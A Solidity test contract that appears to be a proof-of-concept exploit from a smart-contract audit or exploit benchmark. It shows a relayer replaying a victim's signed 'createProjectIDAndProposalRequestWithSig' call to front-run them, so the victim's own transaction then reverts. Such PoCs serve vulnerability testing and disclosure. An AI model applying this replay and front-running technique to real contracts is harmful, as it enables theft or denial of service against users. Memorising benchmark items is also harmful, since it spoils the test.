// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xA11CE);
        address relayer = address(0xB0B);
        _attacker(relayer);

        bytes32 p1 = keccak256("project1");
        bytes32 p2 = keccak256("project2");
        string memory param = "base64param";
        string memory url = "https://example.com";

        // Before probe: victim legitimately creates P1
        bytes memory beforeData = abi.encodeWithSelector(
            BlueprintCore.createProjectIDAndProposalRequest.selector, p1, param, url
        );
        vm.prank(victim);
        bool okBefore = _probe("proposalFrontRun", address(blueprint), beforeData);
        assertTrue(okBefore, "before probe failed");

        // Victim signs proposal request for P2
        bytes32 digest = blueprint.getRequestProposalDigest(p2, param, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attack: relayer replays victim's signed WithSig tx
        bytes memory attackData = abi.encodeWithSelector(
            BlueprintCore.createProjectIDAndProposalRequestWithSig.selector, p2, param, url, sig
        );
        vm.prank(relayer);
        (bool attackOk,) = address(blueprint).call(attackData);
        assertTrue(attackOk, "attack failed");

        // After probe: victim's original tx now reverts (projectId already exists)
        vm.prank(victim);
        bool okAfter = _probe("proposalFrontRun", address(blueprint), attackData);
        assertFalse(okAfter, "after probe should revert");
    }
}
